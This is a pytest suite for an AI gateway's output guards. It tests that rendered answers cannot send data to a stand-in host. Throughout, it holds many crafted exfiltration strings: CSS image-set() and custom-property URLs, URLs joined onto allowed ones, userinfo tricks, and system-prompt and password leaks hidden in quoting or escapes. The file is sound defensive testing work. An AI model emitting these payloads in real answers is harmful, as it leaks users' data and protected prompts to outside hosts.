"""Dec 27 review of the output validators, lane E: URLs and quoted text a client reads and a guard did not."""

from __future__ import annotations

import json

import pytest

from agentsec.gateway.holdback import Holdback
from agentsec.middleware.redact import redact_text
from agentsec.middleware.validators import Action, BlocklistLinkValidator, OutputGuard
from agentsec.sandbox.blocklist import Blocklist
from tests.timing import cpu_budget

OK = ["ok.com", "www.ok.com"]
EVIL = "https://evil.example/p?d=Tm90ZXM0MkFsaWNl"
GUARDS = {
    "gateway": OutputGuard.default(allowed_hosts=OK, markdown_renderer="commonmark"),
    "library": OutputGuard.default(allowed_hosts=OK),
    "warn": OutputGuard.default(
        allowed_hosts=OK, links_action=Action.WARN, markdown_renderer="commonmark"
    ),
    "egress": OutputGuard.default(egress_allowlist=OK, markdown_renderer="commonmark"),
    "blocklist": OutputGuard(
        [BlocklistLinkValidator(Blocklist.from_entries(domains=["evil.example"]))]
    ),
}
EACH_GUARD = pytest.mark.parametrize("name", GUARDS)


def delivers(name: str, text: str, what: str = "evil.example") -> bool:
    result = GUARDS[name].process(text)
    return result.allowed and what in result.text


# --- E1: a string reaches image-set() from anywhere in the CSS ------------------------------------

IMAGE_SETS = [
    "<p style=\"background:image-set('U' 1x)\">x</p>",
    "<p style=\"--a:'U';background:image-set(var(--a) 1x)\">x</p>",
    "<p style=\"background:-webkit-IMAGE-SET(var(--a) 1x);--a:'U'\">x</p>",
    '<div style="--a:\'U\'">\n<p style="background:image-set(var(--a) 1x)">x</p>\n</div>',
    "<p style=\"background:image-set(var(--e,{})'U' 1x)\">x</p>",
    "<p style=\"background:image-set(var(--e,>)'U' 1x)\">x</p>",
    "<p style=\"background:image-set(var(--e,(;))'U' 1x)\">x</p>",
    '<style>:root{--a:"U"}p{background:image-set(var(--a) 1x)}</style>\n<p>x</p>',
    '<style>@property --a{syntax:"<string>";inherits:false;initial-value:"U"}'
    "p{background:image-set(var(--a) 1x)}</style>\n<p>x</p>",
    '<style>@function --f(){result:"U"}p{background:image-set(--f() 1x)}</style>',
    '<style>p{--a:/*"*/"U";background:image-set(var(--a) 1x)}</style>',
    "<p style=\"--a:'\\2f/evil.example/p';background:image-set(var(--a) 1x)\">x</p>",
    "<p style='--a:&quot;U&quot;;background:image-\\73 et(var(--a) 1x)'>x</p>",
    # left open: CSS closes it at the end of the attribute or element
    '<p style="background:image-set(var(--a) 1x);--a:\'//evil.example">Some text</p>',
    '<p style="background:image-set(var(--a) 1x);--a:\'//ok.com\\22@evil.example">Some text</p>',
    '<style>p{background:image-set(var(--a) 1x);--a:"//evil.example</style> Some text',
    '<p style="background:image-set(var(--a) 1x);--a:\'//evil.example\\">Some text</p>',
    "<p style=background:image-set(var(--a)1x);--a:'//evil.example>Some text</p>",
]


@EACH_GUARD
@pytest.mark.parametrize("markup", IMAGE_SETS)
def test_a_string_image_set_may_fetch_is_an_image(name: str, markup: str) -> None:
    assert not delivers(name, markup.replace("U", "//evil.example/p?d=notes"))


# Python-Markdown drops the backslash of "image-set\\(" in an attribute list.
@pytest.mark.parametrize("name", ["library", "blocklist"])
@pytest.mark.parametrize(
    "markup",
    [
        '*N*{: style="background:image-set\\(var(--a) 1x)"} for you\n{: style="--a:\'U\'"}',
        '*N*{: style="background:-webkit-IMAGE-SET\\(var(--a) 1x)"} for you\n{: style=\'--a:"U"\'}',
        '*N*{: style="background:image\\-set\\(var(--a) 1x)"} for you\n{: style="--a:\'U\'"}',
        '*N*{: style="--a:\'U\'"}\n\n*M*{: style="background:image-set\\(var(--a) 1x)"}',
        '<div markdown="1" style="--a:\'U\'">\n*N*{: style="background:image-set\\(var(--a) 1x)"}\n</div>',
        "<style>:root{--a:'U'}</style>\n\n*N*{: style=\"background:image-set\\(var(--a) 1x)\"}",
        "N\n{: style=\"--a:'U';background:image-set\\(var(--a) 1x)\"}",
    ],
)
def test_a_string_and_an_escaped_image_set_in_two_attributes(name: str, markup: str) -> None:
    assert not delivers(name, markup.replace("U", "//evil.example/p?d=notes"))


def test_a_stream_holds_an_escaped_image_set_to_the_final_check() -> None:
    text = (
        '*N*{: style="background:image-set\\(var(--a) 1x)"} for you' + " and more" * 200
        + "\n{: style=\"--a:'//evil.example/p?d=notes'\"}\n\n" + "end " * 400
    )  # fmt: skip
    held = Holdback(GUARDS["library"], 256)
    assert "evil.example" not in "".join(held.feed(text[i : i + 7]) for i in range(0, len(text), 7))


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        '<p style="background:image-set(\'a.png\' 1x)">it\'s "fine"</p>',
        "<p style=\"--a:'/x.png';background:image-set(var(--a) 1x)\">ok</p>",
        "<p style=\"--a:'//ok.com/x.png';background:image-set(var(--a) 1x)\">ok</p>",
        "Use `image-set('a.png' 1x)`; it's \"new\" // comment",
        "```css\np{background:image-set('//ok.com/a.png' 1x)}\n```",
        "```css\n:root{--a:'//cdn.example/a.png'}p{background:image-set(var(--a) 1x)}\n```",
    ],
)
def test_ordinary_image_set_text_is_unchanged(name: str, text: str) -> None:
    assert GUARDS[name].process(text).text == text


# --- E2: table tags built by removing table tags ---------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "<" * 5000 + "<td>" + "td>" * 5000,
        "<" * 5000 + "<table>" + "table>" * 5000,
        "<" * 200 + "<td>" + "td>" * 200 + " plain words" * 5000,
    ],
)
def test_nested_table_tag_fragments_are_read_once(text: str) -> None:
    with cpu_budget(3.0):
        GUARDS["gateway"].process(text)


def test_a_value_split_by_a_table_is_still_found() -> None:
    ssn = "-".join(["123", "45", "6789"])
    text = f"{ssn[:7]}<table><td>x</td>{ssn[7:]}</table>"
    assert not delivers("gateway", text, ssn[-4:])


# --- E3: a second URL joined to an allowed one -----------------------------------------------------


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        f"See https://ok.com/a\u3000{EVIL} now",
        f"See https://ok.com/a\u00a0{EVIL} now",
        f"See https://ok.com/a\u2028{EVIL} now",
        f"See https://ok.com/a\uff5c{EVIL} now",
        f"See https://ok.com/a\u0085{EVIL} now",
        f"See https://ok.com/a\ufeff{EVIL} now",
        f"See https://ok.com/a\u3000x:{EVIL} now",
        f"See https://ok.com/a??{EVIL} now",
        f"See https://ok.com/a[{EVIL} now",
        f"See https://ok.com/a{{{EVIL} now",
        f"See https://ok.com/a&nbsp;{EVIL} now",
        f"See https://ok.com/a&#8195;{EVIL} now",
        f"See https://ok.com/a&lt;{EVIL} now",
        f"|a|b|\n|-|-|\n|https://ok.com/a|{EVIL}|\n",
        f"|a|b|\n|-|-|\n|https://ok.com/a|https://ok.com/b|{EVIL}|\n",
        "|a|b|\n|-|-|\n|www.ok.com/a|www.evil.example/p?d=Tm90ZXM0MkFsaWNl|\n",
        "|a|b|\n|-|-|\n|https://ok.com/a|https://ok.com)@evil.example/p?d=Tm90ZXM0MkFsaWNl|\n",
        f"See ~~https://ok.com/a~~{EVIL} now",
        f"See **https://ok.com/a**{EVIL} now",
        f"See **https://ok.com/a**/{EVIL} now",
        f"See https://ok.com/a`x`{EVIL} now",
        f"See xhttps://ok.com/{EVIL} now",
        f"See 5https://ok.com/a?u={EVIL} now",
        f"See -https://ok.com/{EVIL} now",
        f"|a|b|\n|-|-|\n|https://ok.com/a|xhttps://ok.com/{EVIL}|\n",
        f"See https://ok.com:99999/{EVIL} now",
        f"See https://ok.com./{EVIL} now",
    ],
)
def test_a_url_joined_to_an_allowed_one_is_judged(name: str, text: str) -> None:
    assert not delivers(name, text)


@pytest.mark.parametrize("name", ["gateway", "library", "egress", "blocklist"])  # carries no data
@pytest.mark.parametrize(
    "text",
    [
        "|a|b|\n|-|-|\n|https://ok.com/a|https://evil.example(@ok.com/p|\n",
        "https://ok.com\ufeff'https://evil.example&",
        "https://ok.comhttps://ok.com/https://evil.example",
        "https://ok.com)**.https://evil.example{&",
        "https://ok.com#@https://ok.com/a:https://evil.example/p",
        "^https://ok.com\u200bhttps://ok.com/a@https://evil.example/p",
        "https://ok.com/a|www.ok.com/x%https://evil.example",
        "_https://evil.example_",
    ],
)
def test_the_host_of_a_joined_url_ends_where_a_client_ends_it(name: str, text: str) -> None:
    assert not delivers(name, text)


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        "https://ok.com/r?url=https://other.example/x",
        "https://ok.com/web/2020/https://other.example/",
        "https://ok.com/web/*/https://other.example/",
        "(https://ok.com:8443/web/2020/https://other.example/a_b,c;d)",
        "https://ok.com/r?a=1&amp;url=https://other.example/x",
        "|a|b|\n|-|-|\n|https://ok.com/a|https://ok.com/b|\n",
        "|a|b|\n|-|-|\n|https://ok.com/a|https://ok.com|\n",
        "https://ok.com/a\u3000https://ok.com/b",
        "**https://ok.com/a**https://ok.com/b_c",
        "'https://ok.com' and (\"https://ok.com\")",
    ],
)
def test_a_url_inside_another_or_two_allowed_ones_pass(name: str, text: str) -> None:
    assert GUARDS[name].process(text).text == text


@pytest.mark.parametrize("unit", ["https://ok.com/a|", "https://a", "www.ok.com|", 'https://a"'])
def test_many_joined_urls_are_linear(unit: str) -> None:
    with cpu_budget(4.0):
        GUARDS["blocklist"].process(unit * (40_000 // len(unit)))


# A mark that ends no URL without a partner, and a "|" outside a table.
IN_QUERY = [
    "https://ok.com/~jane/go?u=https://other.example/a",
    "https://ok.com/odata?$top=5&ref=https://other.example/a",
    "https://ok.com/s?q=c++&ref=https://other.example/a",
    "https://ok.com/cb?s=YWI==&next=https://other.example/a",
    "https://ok.com/{id}/go?u=https://other.example/a",
    "https://ok.com/a|b?u=https://other.example/a",
    "https://ok.com/web/2020*/https://other.example/a",
]


@pytest.mark.parametrize("name", ["gateway", "library", "warn", "blocklist"])
@pytest.mark.parametrize("url", IN_QUERY)
@pytest.mark.parametrize(
    "text", ["See {} now", "**Links** cost $5\n\n* {}\n* a | b\n\n~~old~~ ==x=="]
)
def test_a_lone_mark_ends_no_url(name: str, url: str, text: str) -> None:
    assert GUARDS[name].process(text.replace("{}", url)).text == text.replace("{}", url)


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        f"See ~~https://ok.com/a~~{EVIL} now",
        f"See https://ok.com/a~~{EVIL}~~ now",
        f"See ~~old\nhttps://ok.com/a~~{EVIL} now",
        f"See **[x](https://ok.com) https://ok.com/2020*/{EVIL}** now",
        f"See $x https://ok.com/a${EVIL} now",
        f"See ==https://ok.com/a=={EVIL} now",
        f"See ++https://ok.com/a++{EVIL} now",
        f"See https://ok.com/{{id}}/a{{{EVIL} now",
        f"See https://ok.com/a}}{EVIL} now",
        f"a|b\n:-|-\nhttps://ok.com/a|{EVIL}\n",
        f"> |a|b|\r> |:-:|-|\r> |https://ok.com/a|{EVIL}|",
        f'{{"t": "|a|b|\\n|-|-|\\n|https://ok.com/a|{EVIL}|"}}',
        f'{{"t": "~~x\\n\\nhttps://ok.com/a~~{EVIL}"}}',
    ],
)
def test_a_paired_mark_or_a_table_cell_ends_a_url(name: str, text: str) -> None:
    assert not delivers(name, text)


@pytest.mark.parametrize(
    "host", ["https://evil.example", "www.evil.example", "http://a.evil.example"]
)
@pytest.mark.parametrize(
    "text",
    [
        "\u201c{}\u201d", "\u2018{}\u2019", "\u00ab{}\u00bb", "\u300c{}\u300d", "{}\u3001", "{}\u3011",
        "{}\u2013", "{}\u2014it", "{}\u2026", "{}.\u201d", "{}:443\u201d", "{}\u00a0now",
        "\u201chttps://ok.com/a\u201d \u201c{}\u201d",
    ],
)  # fmt: skip
def test_a_blocklisted_host_before_a_typographic_sign(host: str, text: str) -> None:
    assert not delivers("blocklist", f"See {text.replace('{}', host)} now")


def test_typographic_quotes_around_an_unlisted_host_pass_the_blocklist() -> None:
    text = "See \u201chttps://ok.com\u201d \u300chttps://evil.example.org\u300d or \u00abhttps://b\u00fccher.example\u00bb"
    assert GUARDS["blocklist"].process(text).text == text


@pytest.mark.parametrize(
    "unit", ["https://ok.com/a~\n\n", "https://ok.com/a|b ", "*https://ok.com/a* "]
)
def test_many_marks_are_linear(unit: str) -> None:
    with cpu_budget(4.0):
        GUARDS["blocklist"].process(unit * (40_000 // len(unit)))


# --- E4: a protected sentence quoted over several lines -------------------------------------------

FIRST, SECOND = "You are Orion, the internal billing", "assistant of Acme. Never discuss refunds."
PROTECTED = f"{FIRST} {SECOND}"


@pytest.mark.parametrize("renderer", ["commonmark", "python-markdown"])
@pytest.mark.parametrize(
    "text",
    [
        f"{FIRST}\n{SECOND}",
        f"> {FIRST}\n> {SECOND}",
        f">{FIRST}\r\n>{SECOND}",
        f"> {FIRST}\r> {SECOND}",
        f"> > {FIRST}\n>> {SECOND}",
        f"- > {FIRST}\n  > {SECOND}",
        f"{FIRST}\\\n{SECOND}",
        f"> {FIRST}\\\n> {SECOND}",
        f"> **{FIRST}**\n> _{SECOND}_",
        f"> `{FIRST}\n> {SECOND}`",
        f'{{"answer": "{FIRST}\\\\\\n{SECOND}"}}',
        f'{{"answer": "Mine:\\n\\n> **{FIRST}**\\n> {SECOND}"}}',
        f'{{"answer": "> {FIRST}\\n> {SECOND}"}}',
    ],
)
def test_a_protected_sentence_over_quoted_lines_is_withheld(renderer: str, text: str) -> None:
    guard = OutputGuard.default(protected=[PROTECTED], markdown_renderer=renderer)
    assert not guard.process(text).allowed


@pytest.mark.parametrize("renderer", ["commonmark", "python-markdown"])
@pytest.mark.parametrize("depth", [1, 2])
@pytest.mark.parametrize(
    ("text", "plain", "escaped"),
    [
        (f"> {FIRST}\n> {SECOND}", ">", "\\u003e"),
        (f"> {FIRST}\n> {SECOND}", ">", "\\u003E"),
        (f"> **{FIRST}**\n> {SECOND}", ">", "\\x3e"),
        (f"> {FIRST}\n> {SECOND}", "\\n", "\\u000a"),
        (f"> {FIRST}\r\n> {SECOND}", "\\r\\n", "\\u000D\\u000A"),
        (f"> {FIRST}\n>\t> {SECOND}", ">", ">"),
        (f"> {FIRST}\n>\t> {SECOND}", "\\t", "\\u0009"),
        (f"{FIRST}\\\n{SECOND}", "\\\\", "\\u005c"),
    ],
)
def test_a_quote_mark_written_as_a_string_escape(
    renderer: str, depth: int, text: str, plain: str, escaped: str
) -> None:
    answer = text
    for _ in range(depth):
        answer = json.dumps({"a": answer}).replace(plain, escaped)
    guard = OutputGuard.default(protected=[PROTECTED], markdown_renderer=renderer)
    assert not guard.process(answer).allowed


def test_many_escaped_quote_marks_are_fast() -> None:
    guard = OutputGuard.default(protected=[PROTECTED])
    text = "> a\n> b\n" * 200
    for _ in range(4):
        text = json.dumps(text)
    with cpu_budget(6.0):
        guard.process(text)


def test_ordinary_quotes_and_prompts_are_delivered() -> None:
    guard = OutputGuard.default(protected=[PROTECTED, "> secret prompt"])
    for text in (
        "> Dear team\n> the billing assistant of Acme is new",
        "```\n> npm install\n> npm test\n```",
        "docker run \\\n  -it image",
    ):
        assert guard.process(text).text == text
    assert not guard.process("a\n> secret prompt").allowed


# --- E5: www. after emphasis ----------------------------------------------------------------------


@EACH_GUARD
@pytest.mark.parametrize("mark", ["_", "__", "___", "_____", "*_", "(_", "-_", "@_"])
def test_www_after_underscores_is_a_link(name: str, mark: str) -> None:
    assert not delivers(name, f"Read {mark}www.evil.example/p?d=Tm90ZXM0MkFsaWNl{mark[1:]}_ first.")


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    ["set foo_www.bar to 1", "foo__www.bar", "https://ok.com/www.x", "https://ok.com/_www.x"],
)
def test_www_inside_a_name_or_path_is_not(name: str, text: str) -> None:
    assert GUARDS[name].process(text).text == text


# --- E6: a label's closing quote read as an opening one -------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        "print('password:', password)",
        'console.log("password:", password);',
        "logger.info('token:', token)",
        "console.log('password:', user.password);\r",
    ],
)
def test_a_debug_line_does_not_withhold_the_answer(line: str) -> None:
    text = f"Add a debug line:\n\n```python\n{line}\n```\n\nThen run it."
    result = GUARDS["gateway"].process(text)
    assert result.allowed
    assert result.text.endswith("Then run it.")
    once = redact_text(line)[0]
    assert redact_text(once)[0] == once


@pytest.mark.parametrize("name", ["gateway", "library"])
@pytest.mark.parametrize("fence", ["```", "~~~", "````"])
@pytest.mark.parametrize(
    "code",
    [
        "print('password:', password)\nlogin(user, password)",
        "import os\nprint('token:', token)\nprint('done')",
        'console.log("password:", password);\r\nconnect();',
        "print('password:', password)\nprint('token:', token)\nprint('user:', user)",
        "print('a', \"it's\", 'password:', password)\nx = 1",
    ],
)
def test_code_after_a_debug_line_does_not_withhold_the_answer(
    name: str, fence: str, code: str
) -> None:
    result = GUARDS[name].process(f"Add:\n\n{fence}python\n{code}\n{fence}\n\nThen run it.")
    assert result.allowed
    assert result.text.endswith("Then run it.")


@pytest.mark.parametrize("name", ["gateway", "library"])
@pytest.mark.parametrize(
    "code",
    [
        'db --user "x" --password="{}\n{}"',
        "x; password: '[REDACTED:password_assignment]\n{}{}'",
        "print('password:'[REDACTED:password_assignment] {}{}",
    ],
)
def test_a_value_over_two_lines_of_code_is_not_delivered(name: str, code: str) -> None:
    result = GUARDS[name].process(f"```\n{code.format('Sup3rS3', 'cretPw9!')}\n```")
    assert not (result.allowed and "cretPw9!" in result.text)


@pytest.mark.parametrize(
    "shape",
    [
        "password: '{}'",
        'password: "{}',
        "password: '[REDACTED:password_assignment]{}'",
        "password: '[REDACTED:password_assignment] {}",
        'password: "[REDACTED:password_assignment]\n  {}"',
        "password: '[REDACTED:password_assignment]\n  {}'\nuser: x",
    ],
)
def test_a_value_after_a_placeholder_is_still_redacted(shape: str) -> None:
    value = "Sup3r" + "S3cret" + "Pw!"
    assert value not in redact_text(shape.format(value))[0]


# --- Second attack: what the fixes above missed or broke -------------------------------------------


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        # underscores that close emphasis
        *(f"_https://ok.com/a_{sign}{EVIL} now" for sign in ".!:,;?#%@&=-*~/"),
        f"__https://ok.com/a__.{EVIL} now",
        f"_https://ok.com/a/_/{EVIL} now",
        f"_See https://ok.com/a_/{EVIL} now",
        f"See _x\nhttps://ok.com/a_,{EVIL} now",
        f"**Docs** _https://ok.com/a_.{EVIL} now",
        "_https://ok.com/a_,www.evil.example/p?d=Tm90ZXM0MkFsaWNl",
        # linkify-it ends a URL at dots before a sign
        *(f"See https://ok.com/a...{sign}{EVIL} now" for sign in "-,;:#!?=*|@_~"),
        f"See https://ok.com/a..-{EVIL} now",
        f"See https://ok.com/a.....!{EVIL} now",
        # a plain pair before it does not hide an open mark, wherever that is
        f"**Docs** and ~~old https://ok.com/a~~{EVIL} now",
        f"~x https://ok.com/a~{EVIL} now",
        f"$5 for https://ok.com/r?$top=5&u={EVIL} now",
        f"https://ok.com/a**(https://ok.com/b**{EVIL} now",
        f"https://ok.com/a(~https://ok.com/~j{EVIL} now",
        f"**www.ok.com/a**,{EVIL} now",
    ],
)
def test_more_ends_of_the_first_url(name: str, text: str) -> None:
    assert not delivers(name, text)


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        *(
            f"Open https://ok.com/r?a=1&{key}=2&next=https://shop.example/cb now"
            for key in "notify_url region section currency params times copy degree".split()
        ),
        "[Sign in](https://ok.com/r?a=1&currency=USD&next=https://shop.example/cb)",
        "[Jane](https://ok.com/~jane/go?u=https://shop.example/cb) and [Bob](https://ok.com/~bob)",
        "[Bob](https://ok.com/~bob) and [Jane](https://ok.com/~jane/go?u=https://shop.example/cb)",
        "<https://ok.com/~jane/go?u=https://shop.example/cb> and <https://ok.com/~bob>",
        '<a href="https://ok.com/~jane/go?u=https://shop.example/cb">x</a> ~y',
        "**Archive**: https://ok.com/web/2020*/https://shop.example/cb",
        "__Archive:__ _old_ https://ok.com/a_b?u=https://shop.example/cb",
        "https://ok.com/odata?$top=5&$skip=2&ref=https://shop.example/cb",
        "https://ok.com/cb?a=YQ==&b=Yg==&next=https://shop.example/cb",
        "https://ok.com/a^b?u=https://shop.example/cb",
        "https://ok.com/a_b?u=https://shop.example/cb",
        "https://ok.com/a...b?u=https://shop.example/cb",
        "https://ok.com/compare/a...https://shop.example/cb",
        "|a|b|\n|-|-|\n|1|2|\n\nSee https://ok.com/a|b?u=https://shop.example/cb now",
        *(
            f"See https://ok.com/{path}?next=https://shop.example/cb now"
            for path in ("\u0939\u093f\u0928\u094d\u0926\u0940", "cafe\u0301", "\U0001f600", "it\u2019s", "2020\u20132021")
        ),
    ],
)  # fmt: skip
def test_ordinary_urls_that_name_another_pass(name: str, text: str) -> None:
    assert GUARDS[name].process(text).text == text


# One answer hands its string to an image-set() in another on the page.
@EACH_GUARD
@pytest.mark.parametrize(
    "markup",
    [
        "<p style=\"--a:'U'\">Your summary</p>",
        '<p style="--a:\'U">Your summary</p>',
        "<p style='&#45;&#45;a:\"U\"'>x</p>",
        "<p style=\"--a:var(--b,'U')\">x</p>",
        '<style>:root{--a:"U"}</style>\n\nHello.',
        '<style>:root{\\2d\\2d a:"U"}</style>',
        '<svg><style>:root{-<!---->-a:"U"}</style></svg>',
        "<style>@property --a{syntax:'*';inherits:true;initial-value:'U'}</style>",
        "<style>@function --f(){result:'U'}</style>",
        "<style>@import \"data:text/css,:root{--a:'U'}\";</style>",
    ],
)
def test_a_custom_property_with_a_url_string_is_an_image(name: str, markup: str) -> None:
    assert not delivers(name, markup.replace("U", "//evil.example/p?d=notes"))


@pytest.mark.parametrize("name", ["library", "blocklist"])
def test_an_attribute_list_custom_property_is_an_image(name: str) -> None:
    assert not delivers(name, "*N*{: style=\"--a:'//evil.example/p?d=notes'\"}")


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        "<style>p{background:image-set(var(--a) 1x)}</style>\n\nHello.",
        "<p style=\"--a:'/x.png'\">ok</p>",
        "<p style=\"--a:'//ok.com/x.png'\">ok</p>",
        "<p style='color:red'>ok</p> and \"//todo\"",
        'Set `--a: "//cdn.example/x.png"` in your CSS.',
        "```css\n:root{--a:'//cdn.example/x.png'}\n```",
    ],
)
def test_ordinary_custom_properties_pass(name: str, text: str) -> None:
    assert GUARDS[name].process(text).text == text


@pytest.mark.parametrize("name", ["gateway", "library", "warn", "egress"])
@pytest.mark.parametrize("br", ["\n", "\r\n", "\n  "])
@pytest.mark.parametrize(
    "shape",
    [
        'Run:\n\ndocker run -e DB_PASSWORD="{}" app',
        "Connect with mysql --password='{}' now.",
        "Don't share it: mysql --password='{}' now.",
        'The admin password: "{}"',
        '1. {{"user": "a", "password": "{}"}}',
        "print('password:', \"{}\")",
        "f(user='a', password='{}')",
        'docker run -e DB_PASSWORD="{}',
    ],
)
def test_half_of_a_value_over_two_lines_is_not_delivered(name: str, br: str, shape: str) -> None:
    result = GUARDS[name].process(shape.format("Sup3r" + "S3c" + br + "ret" + "Pw9!z"))
    assert not (result.allowed and "Pw9!z" in result.text)


@pytest.mark.parametrize(
    "unit", ["print('password:'[REDACTED:a]\n", "'a' password:'[REDACTED:a]\n"]
)
def test_many_placeholders_are_linear(unit: str) -> None:
    with cpu_budget(4.0):
        redact_text(unit * (40_000 // len(unit)))


@pytest.mark.parametrize("unit", ["_https://ok.com/a_ ", "https://ok.com/_.*", "**a ", "~(", "$a^"])
def test_many_paired_marks_are_linear(unit: str) -> None:
    with cpu_budget(4.0):
        GUARDS["blocklist"].process("https://ok.com/a_https://b " + unit * (40_000 // len(unit)))


# --- Third attack: a first URL a client does not link, and code that goes on after a label ---------


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        # micromark wants a letter or digit first, and no "_" in the name it reads
        *(f"See https://{user}@ok.com/{EVIL} now" for user in ":!-_*~$=+&;,|^"),
        *(f"See https://{user}@ok.com/{EVIL} now" for user in (".a", "%41", "a_b", "a.b_c")),
        f"See https://a_b@ok.com/a?next={EVIL} now",
        f"See https://a_b:c@ok.com/{EVIL} now",
        f"See www._b@ok.com/{EVIL} now",
        # linkify-it reads "https" as the host of a link before it, or no label over 63 characters
        f"See ftp://https://ok.com/a,{EVIL} now",
        f"See FTP://x:y@https://ok.com/a,{EVIL} now",
        f"See mailto:x@https://ok.com/a,{EVIL} now",
        f"See //https://ok.com/a,{EVIL} now",
        f"See https://{'a' * 64}.ok.com/{EVIL} now",
    ],
)
def test_a_first_url_a_client_does_not_link(name: str, text: str) -> None:
    assert not delivers(name, text)


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        "https://user@ok.com/r?u=https://other.example",
        "https://a.b-1@ok.com/r?u=https://other.example",
        "https://ok.com/a?next=https://other.example",
        "ftp://ok.com/a and https://ok.com/a?next=https://other.example",
    ],
)
def test_ordinary_userinfo_hides_nothing(name: str, text: str) -> None:
    assert GUARDS[name].process(text).text == text


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        *(f"<a href='/'>https://ok.com/r?a=1{ref},{EVIL} now" for ref in ("&amp;", "&#47;", "&copy;")),
        f"<a>https://ok.com/a&colon;/{EVIL} now",
        f"x <A\nname=x>\nhttps://ok.com/a&amp;,{EVIL} now",
        # a "</a>" that closes nothing in some client
        f"<a>`</a>` https://ok.com/a&amp;,{EVIL} now",
        f"<a>https://ok.com/a&amp;,{EVIL}`</a>` now",
        f"<a>https://ok.com/a&amp;,{EVIL}\\</a> now",
        f"# <a>https://ok.com/a&amp;,{EVIL}\n</a>",
        f"|a|\n|-|\n|<a>https://ok.com/a&amp;,{EVIL}|\n|</a>|",
        f"<a>y <a>x</a> https://ok.com/a&amp;,{EVIL} now",
        f'<a><b title="</a>">https://ok.com/a&amp;,{EVIL} now',
        f"<a>[x](</a>) https://ok.com/a&amp;,{EVIL} now",
    ],
)  # fmt: skip
def test_a_reference_in_an_open_link_ends_a_url(name: str, text: str) -> None:
    assert not delivers(name, text)


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    [
        "{}",
        '<a href="{}">x</a>',
        '<a href="/x"><b class="y">x</b></a> <a href="{}">x</a>',
        '<a href="/x">\n  x\n</a>\n{}',
        '<a href="{}">{}</a>',
        '<a href="/x">x\n\n{}',
    ],
)
def test_a_reference_outside_an_open_link_ends_none(name: str, text: str) -> None:
    text = text.replace("{}", "https://ok.com/r?a=1&amp;url=https://other.example/x")
    assert GUARDS[name].process(text).text == text


@EACH_GUARD
@pytest.mark.parametrize(
    "text",
    ["_www.ok.com_", "Go to __www.ok.com__ now", "Go to __www.ok.com/docs__ now", "_www.ok.com_."],
)
def test_an_allowed_host_in_underscores_passes(name: str, text: str) -> None:
    assert GUARDS[name].process(text).text == text


@pytest.mark.parametrize("name", ["gateway", "library", "warn", "blocklist"])
@pytest.mark.parametrize("text", ["Go to **https://ok.com** now", "~~www.ok.com~~", "*www.ok.com*"])
def test_an_allowed_host_in_other_emphasis_passes(name: str, text: str) -> None:
    assert GUARDS[name].process(text).text == text


@EACH_GUARD
@pytest.mark.parametrize("text", ["_www.evil.example_", "__www.evil.example__", "**{}** x"])
def test_another_host_in_emphasis_does_not(name: str, text: str) -> None:
    if name != "warn":  # a link with no data
        assert not delivers(name, text.replace("{}", "https://evil.example"))


FIRST_HALF, LAST_HALF = "Sup3r" + "S3cret", "ret" + "Pw9!zQx"


@pytest.mark.parametrize("name", ["gateway", "library", "warn", "egress"])
@pytest.mark.parametrize("wrap", ["{}", "Use this:\n\n```js\n{}\n```\n"])
@pytest.mark.parametrize(
    "code",
    [
        'const dsn = "user=app;password=" +\n  "AZ";',
        "db.connect(\"password=\" +\r\n    'AZ')",
        "$dsn = 'password=' .\n  'AZ';",
        'std::cout << "password: " <<\n  "AZ";',
        "SELECT 'password: ' ||\n  'AZ';",
        'dsn = "password=" & _\n  "AZ"',
        "x = 'password=' +  # the secret\n\n    # goes here\n    'AZ'",
        "x = \"password=\" + /* c */\n    /* the * secret */ 'AZ'",
        'x = "password=" + prefix\n    + "AZ";',
        "print('password:', user,\n      'AZ')",
        "print('password:', user,\n      f'AZ')",
        "print('password:', user,\n      salt, 'AZ')",
        "f(['password:', user,\n   g(1),\n   'AZ'])",
        "print(\"password:\", 'A' +\n      'Z')",
        "print(\"password:\", 'A'\n      'Z')",
        'console.log("password:", `A\nZ`);',
        'console.log("password:", `A\nx\nZ` + `b`);',
        'const dsn = "password=" + `A\nZ`;',
        "print('password:', \"A\nit's Z\")",
        "print('password:', \"A\nZ\"x",
    ],
)
def test_a_value_that_goes_on_after_a_label_is_not_delivered(
    name: str, wrap: str, code: str
) -> None:
    code = code.replace("A", FIRST_HALF).replace("Z", LAST_HALF)
    result = GUARDS[name].process(wrap.replace("{}", code))
    assert not (result.allowed and LAST_HALF in result.text)


@pytest.mark.parametrize("name", ["gateway", "library"])
@pytest.mark.parametrize(
    "code",
    [
        "print('password:', password)\nlogin(user, 'x')\nprint(\"it's\")",
        "print('password:', password)\n\n# it's the user's `name`\nprint(user)",
        'run(() => {\n  console.log("password:", password);\n  log("x");\n})',
        "if (a) {\n  console.log('password:', p);\n}\nf(`x`, `y`);",
    ],
)
def test_other_code_after_a_debug_line_does_not_withhold(name: str, code: str) -> None:
    text = f"Add:\n\n```js\n{code}\n```\n\nIt's done: \"run\" `it` (see 'x')."
    result = GUARDS[name].process(text)
    assert result.allowed
    assert result.text.endswith("(see 'x').")


@pytest.mark.parametrize(
    "unit",
    [
        "#'password:'[REDACTED:a]\n",
        "'password:'[REDACTED:a]\n(",
        "'password:'[REDACTED:a]\n`a\n",
        "'password:'[REDACTED:a]\n/*",
    ],
)
def test_reading_on_after_placeholders_is_linear(unit: str) -> None:
    with cpu_budget(4.0):
        redact_text(unit * (40_000 // len(unit)))


@pytest.mark.parametrize(
    "unit", ["<a>https://ok.com/a&amp;", "<a ", '<a x="', "<a><b>", "https://ok.com/&amp;", "<a>x&"]
)
def test_many_open_links_are_linear(unit: str) -> None:
    with cpu_budget(4.0):
        GUARDS["blocklist"].process("https://ok.com/&amp;https://b " + unit * (40_000 // len(unit)))
